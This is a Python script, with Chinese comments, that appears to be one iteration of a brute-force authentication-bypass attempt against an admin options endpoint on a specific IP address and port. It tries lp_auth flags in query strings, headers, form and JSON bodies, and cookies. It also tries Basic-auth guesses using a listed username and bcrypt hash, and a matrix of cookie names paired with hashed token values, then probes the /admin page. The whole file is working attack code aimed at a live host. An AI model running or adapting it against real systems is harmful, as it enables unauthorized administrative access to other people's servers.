# -*- coding: utf-8 -*-
"""t88: 重修 t87 —— 带异常打印，慢速节奏"""
import hashlib, base64, time
import requests

BASE = "http://110.42.47.164:32092"
ADM = "/lp-json/lp/v2/admin/options"
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"

ERR = []

def call(path, method="GET", params=None, data=None, jsonb=None, headers=None):
    last = None
    for i in range(4):
        try:
            r = requests.request(method, BASE + path, params=params, data=data, json=jsonb,
                                 headers=headers or {}, timeout=20, allow_redirects=False)
            return r
        except Exception as e:
            last = e
            time.sleep(0.4 * (i + 1))
    ERR.append((path, repr(last)[:120]))
    return None

def tag(r):
    if r is None: return "FAIL"
    b = r.text.strip().replace("\n", " ")
    if '"rest_forbidden"' in b: return "403"
    if r.status_code == 200: return "200:" + b[:160]
    return "%d:%s" % (r.status_code, b[:120])

print("=== 0. 基线 ===")
print("  ADM plain            ->", tag(call(ADM)))
print("  ADM lp_auth cookie   ->", tag(call(ADM, headers={"Cookie": "lp_auth=1"})))

print("\n=== 1. lp_auth 各通道 ===")
cases = [
    ("query lp_auth=1",                 dict(params={"lp_auth": "1"})),
    ("query lp_auth[]=1",               dict(params={"lp_auth[]": "1"})),
    ("header X-LP-Auth: 1",             dict(headers={"X-LP-Auth": "1"})),
    ("header lp_auth: 1",               dict(headers={"lp_auth": "1"})),
    ("POST form lp_auth=1",             dict(method="POST", data={"lp_auth": "1"})),
    ("POST json lp_auth=1",             dict(method="POST", jsonb={"lp_auth": "1"})),
    ("POST form + cookie",              dict(method="POST", data={"lp_auth": "1"}, headers={"Cookie": "lp_auth=1"})),
    ("query+POST+cookie",               dict(method="POST", params={"lp_auth": "1"}, data={"lp_auth": "1"}, headers={"Cookie": "lp_auth=1"})),
    ("query auth=1",                    dict(params={"auth": "1"})),
    ("query is_admin=1",                dict(params={"is_admin": "1"})),
    ("query admin=1",                   dict(params={"admin": "1"})),
    ("cookie lp_auth=1; Path=/",        dict(headers={"Cookie": "lp_auth=1; Path=/"})),
    ("cookie lp_auth =1",               dict(headers={"Cookie": "lp_auth =1"})),
    ("cookie LP_AUTH=1",                dict(headers={"Cookie": "LP_AUTH=1"})),
    ("cookie lp_auth=1 (double)",       dict(headers={"Cookie": "lp_auth=0; lp_auth=1"})),
]
for name, kw in cases:
    print("  %-34s -> %s" % (name, tag(call(ADM, **kw))))

print("\n=== 2. Basic 变体 ===")
for u, p in [(USER, ""), (USER, "admin"), (USER, HASH), (USER, HASH[7:]), (USER, "7f59bf"),
             ("admin", HASH), (USER, USER)]:
    h = {"Authorization": "Basic " + base64.b64encode(("%s:%s" % (u, p)).encode()).decode()}
    print("  Basic %-12s/%-20s -> %s" % (u or "''", (p or "''")[:20], tag(call(ADM, headers=h))))

print("\n=== 3. 单 cookie token 矩阵（精简） ===")
vals = {
    "user": USER, "suffix": "7f59bf", "1": "1", "true": "true", "admin": "admin",
    "md5u": hashlib.md5(USER.encode()).hexdigest(),
    "sha1u": hashlib.sha1(USER.encode()).hexdigest(),
    "sha256u": hashlib.sha256(USER.encode()).hexdigest(),
    "md5h": hashlib.md5(HASH.encode()).hexdigest(),
    "sha256h": hashlib.sha256(HASH.encode()).hexdigest(),
    "md5salt": hashlib.md5(HASH[7:29].encode()).hexdigest(),
    "rawl": HASH,
}
names = ["lp_auth", "lp_admin", "lp_token", "lp_session", "lp_user", "lp_username",
         "lp_uid", "lp_login", "lp_credential", "lp_key", "lp_secret", "lp_sign",
         "PHPSESSID", "litepress_admin", "litepress_auth", "admin", "auth", "token",
         "session", "is_admin", "role"]
hits = 0
for n in names:
    for vn, v in vals.items():
        t = tag(call(ADM, headers={"Cookie": "%s=%s" % (n, v)}))
        if t not in ("403", "FAIL"):
            print("  *** %s=%s -> %s" % (n, vn, t)); hits += 1
print("  单 cookie 命中 %d / %d 组" % (hits, len(names) * len(vals)))

print("\n=== 4. lp_auth=1 组合 ===")
hits2 = 0
for n in names:
    if n == "lp_auth": continue
    for vn, v in vals.items():
        t = tag(call(ADM, headers={"Cookie": "lp_auth=1; %s=%s" % (n, v)}))
        if t not in ("403", "FAIL"):
            print("  *** lp_auth=1;%s=%s -> %s" % (n, vn, t)); hits2 += 1
print("  组合命中 %d" % hits2)

print("\n=== 5. /admin HTML 用 $_REQUEST? ===")
r = call("/admin", params={"lp_auth": "1"})
print("  /admin?lp_auth=1 -> %d len=%d dashboard=%s" % (r.status_code, len(r.content), "仪表盘" in r.text))
r = call("/admin", method="POST", data={"lp_auth": "1"}, headers={"Cookie": "lp_auth=1"})
print("  POST /admin + cookie -> %d len=%d" % (r.status_code, len(r.content)))

print("\n=== 错误样本 ===")
for p, e in ERR[:8]:
    print("  ", p, e)
print("  总计异常 %d 次 / %d 次请求" % (len(ERR), len(names)*len(vals)*2 + 25))
